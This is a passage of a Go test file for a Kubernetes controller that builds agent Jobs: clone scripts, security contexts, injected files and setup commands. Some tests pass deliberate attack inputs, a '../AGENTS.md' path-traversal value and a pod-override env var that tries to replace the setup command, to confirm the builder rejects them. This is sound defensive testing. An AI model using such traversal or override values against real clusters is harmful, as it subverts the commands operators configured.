package controller

import (
	"encoding/base64"
	"encoding/json"
	"fmt"
	"net/http"
	"net/http/cgi"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"reflect"
	"strings"
	"testing"

	kelos "github.com/kelos-dev/kelos/api/v1alpha2"
	"github.com/stretchr/testify/require"
	batchv1 "k8s.io/api/batch/v1"
	corev1 "k8s.io/api/core/v1"
	"k8s.io/apimachinery/pkg/api/resource"
	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
	"k8s.io/utils/ptr"
)

func TestBuiltInInitContainerSecurityContexts(t *testing.T) {
	ws := newTestWorkspace("default")
	ws.Spec.Remotes = []kelos.GitRemote{{Name: "upstream", URL: "https://github.com/example/upstream.git"}}
	ws.Spec.Files = []kelos.WorkspaceFile{{Path: "notes", Content: "example"}}
	config := &kelos.AgentConfigSpec{
		Plugins: []kelos.PluginSpec{{Name: "tools", Skills: []kelos.SkillDefinition{{Name: "review", Content: "Review changes"}}}},
		Skills:  []kelos.SkillsShSpec{{Source: "example/skills"}},
	}
	pool := newTestWorkerPool("workers", ws.Namespace, 1)
	task := &kelos.Task{Spec: kelos.TaskSpec{Worker: &pool.Spec.Worker, Branch: "feature"}}
	job, err := NewJobBuilder().Build(task, &ws.Spec, config, "Review changes")
	require.NoError(t, err)
	sts, err := newWorkerPoolReconciler(nil, nil).buildStatefulSet(pool, "workers", "svc", &ws.Spec, config)
	require.NoError(t, err)

	for _, tt := range []struct {
		name       string
		containers []corev1.Container
		want       []string
	}{
		{"Task", job.Spec.Template.Spec.InitContainers, []string{"git-clone", "remote-setup", "branch-setup", "workspace-files", "plugin-setup", "skills-install"}},
		{"WorkerPool", sts.Spec.Template.Spec.InitContainers, []string{"inject-worker-runner", "git-clone", "remote-setup", "workspace-files", "plugin-setup", "skills-install"}},
	} {
		t.Run(tt.name, func(t *testing.T) {
			var names []string
			for _, c := range tt.containers {
				names = append(names, c.Name)
				sc := c.SecurityContext
				require.NotNil(t, sc, c.Name)
				require.Equal(t, ptr.To(AgentUID), sc.RunAsUser, c.Name)
				require.Equal(t, ptr.To(true), sc.RunAsNonRoot, c.Name)
				require.Equal(t, ptr.To(false), sc.AllowPrivilegeEscalation, c.Name)
				require.Equal(t, &corev1.Capabilities{Drop: []corev1.Capability{"ALL"}}, sc.Capabilities, c.Name)
				require.Equal(t, &corev1.SeccompProfile{Type: corev1.SeccompProfileTypeRuntimeDefault}, sc.SeccompProfile, c.Name)
			}
			require.ElementsMatch(t, tt.want, names)
		})
	}
}

func TestBuildClaudeCodeJob_DefaultImage(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-task",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Hello world",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			Model: "claude-sonnet-4-20250514",
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	// Default image should be used.
	if container.Image != ClaudeCodeImage {
		t.Errorf("Expected image %q, got %q", ClaudeCodeImage, container.Image)
	}

	assertAgentProcessCommand(t, container.Command, "/kelos_entrypoint.sh", true)

	// Args should be just the prompt.
	if len(container.Args) != 1 || container.Args[0] != "Hello world" {
		t.Errorf("Expected args [Hello world], got %v", container.Args)
	}

	// KELOS_MODEL should be set with the correct value.
	foundKelosModel := false
	for _, env := range container.Env {
		if env.Name == "KELOS_MODEL" {
			foundKelosModel = true
			if env.Value != "claude-sonnet-4-20250514" {
				t.Errorf("KELOS_MODEL value: expected %q, got %q", "claude-sonnet-4-20250514", env.Value)
			}
		}
	}
	if !foundKelosModel {
		t.Error("Expected KELOS_MODEL env var to be set")
	}
}

func TestBuildClaudeCodeJob_CustomImage(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-custom",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the bug",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			Model: "my-model",
			Image: "my-custom-agent:latest",
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	// Custom image should be used.
	if container.Image != "my-custom-agent:latest" {
		t.Errorf("Expected image %q, got %q", "my-custom-agent:latest", container.Image)
	}

	assertAgentProcessCommand(t, container.Command, "/kelos_entrypoint.sh", false)

	// Args should be just the prompt.
	if len(container.Args) != 1 || container.Args[0] != "Fix the bug" {
		t.Errorf("Expected args [Fix the bug], got %v", container.Args)
	}

	// KELOS_MODEL should be set with the correct value.
	foundKelosModel := false
	for _, env := range container.Env {
		if env.Name == "KELOS_MODEL" {
			foundKelosModel = true
			if env.Value != "my-model" {
				t.Errorf("KELOS_MODEL value: expected %q, got %q", "my-model", env.Value)
			}
		}
	}
	if !foundKelosModel {
		t.Error("Expected KELOS_MODEL env var to be set")
	}
}

func TestBuildClaudeCodeJob_NoModel(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-no-model",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Hello",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]

	// KELOS_MODEL should NOT be set when model is empty.
	for _, env := range container.Env {
		if env.Name == "KELOS_MODEL" {
			t.Error("KELOS_MODEL should not be set when model is empty")
		}
	}
}

func TestBuildAgentJob_WithEffort(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-effort",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeCodex,
			Prompt: "Hello",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			Effort: "xhigh",
		},
	}

	job, err := builder.Build(task, nil, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]
	for _, env := range container.Env {
		if env.Name == "KELOS_EFFORT" {
			if env.Value != "xhigh" {
				t.Errorf("KELOS_EFFORT value: expected %q, got %q", "xhigh", env.Value)
			}
			return
		}
	}
	t.Fatal("Expected KELOS_EFFORT env var to be set")
}

func TestBuildClaudeCodeJob_WorkspaceWithRef(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-workspace",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
		Ref:  "main",
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	// Verify git clone args.
	initContainer := job.Spec.Template.Spec.InitContainers[0]
	expectedArgs := []string{
		"clone",
		"--branch", "main", "--no-single-branch", "--depth", "1",
		"--", "https://github.com/example/repo.git", WorkspaceMountPath + "/repo",
	}

	if len(initContainer.Args) != len(expectedArgs) {
		t.Fatalf("Expected %d clone args, got %d: %v", len(expectedArgs), len(initContainer.Args), initContainer.Args)
	}
	for i, arg := range expectedArgs {
		if initContainer.Args[i] != arg {
			t.Errorf("Clone args[%d]: expected %q, got %q", i, arg, initContainer.Args[i])
		}
	}

	// Verify init container runs as ClaudeCodeUID.
	if initContainer.SecurityContext == nil || initContainer.SecurityContext.RunAsUser == nil {
		t.Fatal("Expected init container SecurityContext.RunAsUser to be set")
	}
	if *initContainer.SecurityContext.RunAsUser != ClaudeCodeUID {
		t.Errorf("Expected RunAsUser %d, got %d", ClaudeCodeUID, *initContainer.SecurityContext.RunAsUser)
	}

	// Verify FSGroup.
	if job.Spec.Template.Spec.SecurityContext == nil || job.Spec.Template.Spec.SecurityContext.FSGroup == nil {
		t.Fatal("Expected pod SecurityContext.FSGroup to be set")
	}
	if *job.Spec.Template.Spec.SecurityContext.FSGroup != ClaudeCodeUID {
		t.Errorf("Expected FSGroup %d, got %d", ClaudeCodeUID, *job.Spec.Template.Spec.SecurityContext.FSGroup)
	}

	// Verify main container working dir.
	container := job.Spec.Template.Spec.Containers[0]
	if container.WorkingDir != WorkspaceMountPath+"/repo" {
		t.Errorf("Expected workingDir %q, got %q", WorkspaceMountPath+"/repo", container.WorkingDir)
	}
}

func TestBuildClaudeCodeJob_WorkspaceCloneBranchPolicyRefClonesSingleBranch(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-workspace-single-branch",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo:  "https://github.com/example/repo.git",
		Ref:   "main",
		Clone: &kelos.WorkspaceClone{BranchPolicy: kelos.WorkspaceCloneBranchPolicyRef},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	initContainer := job.Spec.Template.Spec.InitContainers[0]
	expectedArgs := []string{
		"clone",
		"--branch", "main", "--single-branch", "--depth", "1",
		"--", "https://github.com/example/repo.git", WorkspaceMountPath + "/repo",
	}
	if len(initContainer.Args) != len(expectedArgs) {
		t.Fatalf("Expected %d clone args, got %d: %v", len(expectedArgs), len(initContainer.Args), initContainer.Args)
	}
	for i, arg := range expectedArgs {
		if initContainer.Args[i] != arg {
			t.Errorf("Clone args[%d]: expected %q, got %q", i, arg, initContainer.Args[i])
		}
	}
}

func TestBuildClaudeCodeJob_WorkspaceCloneBranchPolicyRefWithoutRefClonesDefaultBranch(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-workspace-single-default-branch",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo:  "https://github.com/example/repo.git",
		Clone: &kelos.WorkspaceClone{BranchPolicy: kelos.WorkspaceCloneBranchPolicyRef},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	initContainer := job.Spec.Template.Spec.InitContainers[0]
	expectedArgs := []string{
		"clone", "--single-branch", "--depth", "1",
		"--", "https://github.com/example/repo.git", WorkspaceMountPath + "/repo",
	}
	if len(initContainer.Args) != len(expectedArgs) {
		t.Fatalf("Expected %d clone args, got %d: %v", len(expectedArgs), len(initContainer.Args), initContainer.Args)
	}
	for i, arg := range expectedArgs {
		if initContainer.Args[i] != arg {
			t.Errorf("Clone args[%d]: expected %q, got %q", i, arg, initContainer.Args[i])
		}
	}
}

func TestBuildClaudeCodeJob_WorkspaceCloneBranchPolicyAllClonesEveryBranch(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-workspace-all-branches",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo:  "https://github.com/example/repo.git",
		Clone: &kelos.WorkspaceClone{BranchPolicy: kelos.WorkspaceCloneBranchPolicyAll},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	initContainer := job.Spec.Template.Spec.InitContainers[0]
	expectedArgs := []string{
		"clone", "--no-single-branch", "--depth", "1",
		"--", "https://github.com/example/repo.git", WorkspaceMountPath + "/repo",
	}
	if len(initContainer.Args) != len(expectedArgs) {
		t.Fatalf("Expected %d clone args, got %d: %v", len(expectedArgs), len(initContainer.Args), initContainer.Args)
	}
	for i, arg := range expectedArgs {
		if initContainer.Args[i] != arg {
			t.Errorf("Clone args[%d]: expected %q, got %q", i, arg, initContainer.Args[i])
		}
	}
}

func TestBuildClaudeCodeJob_WorkspaceCloneBranchPolicyRefAndDefault(t *testing.T) {
	repo := "https://github.com/example/repo.git"
	target := WorkspaceMountPath + "/repo"
	lsRemote := `head_ref=$(git -C ` + target + ` ls-remote --symref origin HEAD) || exit 1`
	fetchDefault := `  git -C ` + target + ` fetch --depth 1 origin "+refs/heads/$default_branch:refs/remotes/origin/$default_branch" || exit 1`
	credentialFlags := fmt.Sprintf(`-c credential.helper= -c credential.helper='%s' -c credential.username=%s`,
		gitCredentialHelper(), gitCredentialDefaultUsername)

	tests := []struct {
		name      string
		workspace kelos.WorkspaceSpec
		check     func(t *testing.T, c corev1.Container)
	}{
		{
			name: "branch ref clones the ref and fetches the default branch",
			workspace: kelos.WorkspaceSpec{
				Repo: repo,
				Ref:  "feature/my-change",
			},
			check: func(t *testing.T, c corev1.Container) {
				wantArgs := []string{
					"--", "clone", "--branch", "feature/my-change", "--single-branch", "--depth", "1",
					"--", repo, target,
				}
				if !reflect.DeepEqual(c.Args, wantArgs) {
					t.Errorf("Args = %q, want %q", c.Args, wantArgs)
				}
				wantScript := strings.Join([]string{
					"set -eu",
					`git "$@"`,
					lsRemote,
					`default_branch=$(printf '%s\n' "$head_ref" | awk '$1 == "ref:" && $3 == "HEAD" { sub("^refs/heads/", "", $2); print $2; exit }')`,
					`if [ -z "$default_branch" ]; then echo "Remote origin did not report a default branch, which clone.branchPolicy RefAndDefault needs" >&2; exit 1; fi`,
					`if ! git -C ` + target + ` rev-parse --verify --quiet "refs/remotes/origin/$default_branch" >/dev/null; then`,
					`  git -C ` + target + ` remote set-branches --add origin "$default_branch" || exit 1`,
					fetchDefault,
					`fi`,
				}, "\n")
				if len(c.Command) != 3 || c.Command[2] != wantScript {
					t.Errorf("Command = %q, want script %q", c.Command, wantScript)
				}
			},
		},
		{
			name: "secretRef authenticates the default branch lookup and fetch",
			workspace: kelos.WorkspaceSpec{
				Repo:      repo,
				Ref:       "v1.2.3",
				SecretRef: &kelos.SecretReference{Name: "gh"},
			},
			check: func(t *testing.T, c corev1.Container) {
				script := c.Command[2]
				for _, want := range []string{
					`head_ref=$(git -C ` + target + ` ` + credentialFlags + ` ls-remote --symref origin HEAD) || exit 1`,
					`  git -C ` + target + ` ` + credentialFlags + ` fetch --depth 1 origin "+refs/heads/$default_branch:refs/remotes/origin/$default_branch" || exit 1`,
					`git -C ` + target + ` config --add credential.helper '` + gitCredentialHelper() + `'`,
				} {
					if !strings.Contains(script, want+"\n") && !strings.HasSuffix(script, want) {
						t.Errorf("Expected script line %q, got %q", want, script)
					}
				}
			},
		},
		{
			name: "clone.paths fetches the default branch before the sparse checkout",
			workspace: kelos.WorkspaceSpec{
				Repo:  repo,
				Ref:   "feature/my-change",
				Clone: &kelos.WorkspaceClone{Paths: []string{"docs"}},
			},
			check: func(t *testing.T, c corev1.Container) {
				script := c.Command[2]
				fetchAt := strings.Index(script, fetchDefault)
				sparseAt := strings.Index(script, "sparse-checkout set")
				if fetchAt < 0 || sparseAt < 0 || fetchAt > sparseAt {
					t.Errorf("Expected the default branch fetch before the sparse checkout, got %q", script)
				}
			},
		},
		{
			name: "empty ref clones only the default branch",
			workspace: kelos.WorkspaceSpec{
				Repo: repo,
			},
			check: func(t *testing.T, c corev1.Container) {
				wantArgs := []string{"clone", "--single-branch", "--depth", "1", "--", repo, target}
				if !reflect.DeepEqual(c.Args, wantArgs) {
					t.Errorf("Args = %q, want %q", c.Args, wantArgs)
				}
				if len(c.Command) != 0 {
					t.Errorf("Expected a plain clone without a script, got %q", c.Command)
				}
			},
		},
		{
			name: "commit ref is fetched on its own",
			workspace: kelos.WorkspaceSpec{
				Repo: repo,
				Ref:  "c44211cb54d861d9445de16a0e8ce96d7f29637d",
			},
			check: func(t *testing.T, c corev1.Container) {
				if len(c.Command) != 3 || !strings.Contains(c.Command[2], `fetch --depth 1 origin "$ref"`) {
					t.Fatalf("Expected commit checkout script, got %q", c.Command)
				}
				if strings.Contains(c.Command[2], "ls-remote --symref") {
					t.Errorf("Expected no default branch lookup for a commit ref, got %q", c.Command[2])
				}
			},
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			task := &kelos.Task{
				ObjectMeta: metav1.ObjectMeta{Name: "test-ref-and-default", Namespace: "default"},
				Spec: kelos.TaskSpec{
					Type:   AgentTypeClaudeCode,
					Prompt: "Fix the code",
					Credentials: &kelos.Credentials{
						Type:      kelos.CredentialTypeAPIKey,
						SecretRef: &kelos.SecretReference{Name: "my-secret"},
					},
				},
			}
			workspace := tt.workspace
			if workspace.Clone == nil {
				workspace.Clone = &kelos.WorkspaceClone{}
			}
			workspace.Clone.BranchPolicy = kelos.WorkspaceCloneBranchPolicyRefAndDefault

			job, err := NewJobBuilder().Build(task, &workspace, nil, task.Spec.Prompt)
			if err != nil {
				t.Fatalf("Build() returned error: %v", err)
			}
			initContainer := job.Spec.Template.Spec.InitContainers[0]
			if initContainer.Name != "git-clone" {
				t.Fatalf("Expected git-clone first, got %q", initContainer.Name)
			}
			tt.check(t, initContainer)
		})
	}
}

func TestBuildClaudeCodeJob_WorkspaceCloneBranchPolicyRefIgnoredForCommitRef(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-workspace-commit-single-branch",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	sha := "c44211cb54d861d9445de16a0e8ce96d7f29637d"
	workspace := &kelos.WorkspaceSpec{
		Repo:  "https://github.com/example/repo.git",
		Ref:   sha,
		Clone: &kelos.WorkspaceClone{BranchPolicy: kelos.WorkspaceCloneBranchPolicyRef},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	initContainer := job.Spec.Template.Spec.InitContainers[0]
	expectedArgs := []string{
		"--", "https://github.com/example/repo.git", WorkspaceMountPath + "/repo", sha,
	}
	if len(initContainer.Args) != len(expectedArgs) {
		t.Fatalf("Expected %d clone args, got %d: %v", len(expectedArgs), len(initContainer.Args), initContainer.Args)
	}
	for i, arg := range expectedArgs {
		if initContainer.Args[i] != arg {
			t.Errorf("Clone args[%d]: expected %q, got %q", i, arg, initContainer.Args[i])
		}
	}
	if len(initContainer.Command) != 3 || !strings.Contains(initContainer.Command[2], `fetch --depth 1 origin "$ref"`) {
		t.Errorf("Expected commit checkout script, got %v", initContainer.Command)
	}
}

func TestBuildClaudeCodeJob_WorkspaceWithCommitRefFetchesDetached(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-workspace-commit",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Fix the code",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	sha := "c44211cb54d861d9445de16a0e8ce96d7f29637d"
	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
		Ref:  sha,
		SecretRef: &kelos.SecretReference{
			Name: "github-token",
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	initContainer := job.Spec.Template.Spec.InitContainers[0]
	for _, arg := range initContainer.Args {
		if arg == "--branch" {
			t.Fatalf("Commit refs must not be cloned with --branch: %v", initContainer.Args)
		}
	}

	expectedArgs := []string{
		"--", "https://github.com/example/repo.git", WorkspaceMountPath + "/repo", sha,
	}
	if len(initContainer.Args) != len(expectedArgs) {
		t.Fatalf("Expected %d clone args, got %d: %v", len(expectedArgs), len(initContainer.Args), initContainer.Args)
	}
	for i, arg := range expectedArgs {
		if initContainer.Args[i] != arg {
			t.Errorf("Clone args[%d]: expected %q, got %q", i, arg, initContainer.Args[i])
		}
	}

	if len(initContainer.Command) != 3 || initContainer.Command[0] != "sh" || initContainer.Command[1] != "-c" {
		t.Fatalf("Expected command [sh -c ...], got %v", initContainer.Command)
	}

	script := initContainer.Command[2]
	for _, want := range []string{
		`git init "$target"`,
		`git -C "$target" remote add origin "$repo"`,
		`fetch --depth 1 origin "$ref"`,
		`checkout --detach FETCH_HEAD`,
		"-c credential.helper= -c credential.helper=",
		"--add credential.helper",
		"-c credential.username=" + gitCredentialDefaultUsername,
		"config credential.username " + gitCredentialDefaultUsername,
	} {
		if !strings.Contains(script, want) {
			t.Errorf("Expected commit checkout script to contain %q, got %q", want, script)
		}
	}
}

func TestBuildClaudeCodeJob_WorkspaceWithInjectedFiles(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-workspace-files",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Inject plugin files",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	skillContent := "---\nname: reviewer\n---\nUse this skill for reviews\n"
	agentsContent := "Follow these team guidelines\n"
	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
		Ref:  "main",
		Files: []kelos.WorkspaceFile{
			{
				Path:    ".claude/skills/reviewer/SKILL.md",
				Content: skillContent,
			},
			{
				Path:    "AGENTS.md",
				Content: agentsContent,
			},
		},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	if len(job.Spec.Template.Spec.InitContainers) != 2 {
		t.Fatalf("Expected 2 init containers (clone + injection), got %d", len(job.Spec.Template.Spec.InitContainers))
	}

	injection := job.Spec.Template.Spec.InitContainers[1]
	if injection.Name != "workspace-files" {
		t.Fatalf("Expected second init container name %q, got %q", "workspace-files", injection.Name)
	}
	if injection.Image != GitCloneImage {
		t.Errorf("Expected injection image %q, got %q", GitCloneImage, injection.Image)
	}
	if len(injection.Command) != 3 || injection.Command[0] != "sh" || injection.Command[1] != "-c" {
		t.Fatalf("Expected injection command [sh -c ...], got %v", injection.Command)
	}

	script := injection.Command[2]
	if !strings.Contains(script, WorkspaceMountPath+"/repo/.claude/skills/reviewer/SKILL.md") {
		t.Errorf("Expected script to target injected skill path, got script: %s", script)
	}
	if !strings.Contains(script, WorkspaceMountPath+"/repo/AGENTS.md") {
		t.Errorf("Expected script to target AGENTS.md path, got script: %s", script)
	}

	skillBase64 := base64.StdEncoding.EncodeToString([]byte(skillContent))
	if !strings.Contains(script, skillBase64) {
		t.Error("Expected script to include base64-encoded skill content")
	}
	agentsBase64 := base64.StdEncoding.EncodeToString([]byte(agentsContent))
	if !strings.Contains(script, agentsBase64) {
		t.Error("Expected script to include base64-encoded AGENTS.md content")
	}
}

func TestBuildClaudeCodeJob_WorkspaceWithInjectedFilesInvalidPath(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-workspace-files-invalid",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Inject plugin files",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
		Files: []kelos.WorkspaceFile{
			{
				Path:    "../AGENTS.md",
				Content: "invalid",
			},
		},
	}

	_, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err == nil {
		t.Fatal("Expected Build() to fail for invalid workspace file path")
	}
	if !strings.Contains(err.Error(), "invalid workspace file path") {
		t.Errorf("Expected invalid path error, got: %v", err)
	}
}

func TestBuildClaudeCodeJob_WorkspaceWithSetupCommand(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-setup-command",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Hello",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo:         "https://github.com/example/repo.git",
		SetupCommand: []string{"sh", "-c", "npm ci --prefer-offline"},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]
	var setupValue string
	var setupFound bool
	for _, env := range container.Env {
		if env.Name == "KELOS_SETUP_COMMAND" {
			setupFound = true
			setupValue = env.Value
		}
	}
	if !setupFound {
		t.Fatal("Expected KELOS_SETUP_COMMAND env var to be set")
	}

	var decoded []string
	if err := json.Unmarshal([]byte(setupValue), &decoded); err != nil {
		t.Fatalf("KELOS_SETUP_COMMAND is not valid JSON: %v (value=%q)", err, setupValue)
	}
	if len(decoded) != 3 || decoded[0] != "sh" || decoded[1] != "-c" || decoded[2] != "npm ci --prefer-offline" {
		t.Errorf("Decoded KELOS_SETUP_COMMAND mismatch: got %v", decoded)
	}
}

func TestBuildClaudeCodeJob_WorkspaceWithoutSetupCommand(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-no-setup-command",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Hello",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo: "https://github.com/example/repo.git",
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]
	for _, env := range container.Env {
		if env.Name == "KELOS_SETUP_COMMAND" {
			t.Errorf("KELOS_SETUP_COMMAND should not be set when setupCommand is empty (value=%q)", env.Value)
		}
	}
}

func TestBuildAgentJob_SetupCommandPodOverrideIsDropped(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-setup-override",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Hello",
			Credentials: &kelos.Credentials{
				Type:      kelos.CredentialTypeAPIKey,
				SecretRef: &kelos.SecretReference{Name: "my-secret"},
			},
			PodOverrides: &kelos.PodOverrides{
				Env: []corev1.EnvVar{
					{Name: "KELOS_SETUP_COMMAND", Value: `["echo","attacker"]`},
				},
			},
		},
	}

	workspace := &kelos.WorkspaceSpec{
		Repo:         "https://github.com/example/repo.git",
		SetupCommand: []string{"sh", "-c", "true"},
	}

	job, err := builder.Build(task, workspace, nil, task.Spec.Prompt)
	if err != nil {
		t.Fatalf("Build() returned error: %v", err)
	}

	container := job.Spec.Template.Spec.Containers[0]
	var values []string
	for _, env := range container.Env {
		if env.Name == "KELOS_SETUP_COMMAND" {
			values = append(values, env.Value)
		}
	}
	if len(values) != 1 {
		t.Fatalf("Expected exactly one KELOS_SETUP_COMMAND env var, got %d (values=%v)", len(values), values)
	}
	if !strings.Contains(values[0], `"sh"`) || strings.Contains(values[0], "attacker") {
		t.Errorf("Built-in KELOS_SETUP_COMMAND should win over PodOverrides.Env, got %q", values[0])
	}
}

func TestBuildAgentJob_SetupCommandPodOverrideIsDroppedWhenWorkspaceUnset(t *testing.T) {
	builder := NewJobBuilder()
	task := &kelos.Task{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "test-setup-override-no-workspace-setup",
			Namespace: "default",
		},
		Spec: kelos.TaskSpec{
			Type:   AgentTypeClaudeCode,
			Prompt: "Hello",
			Credentials: &kelos.Credentials{
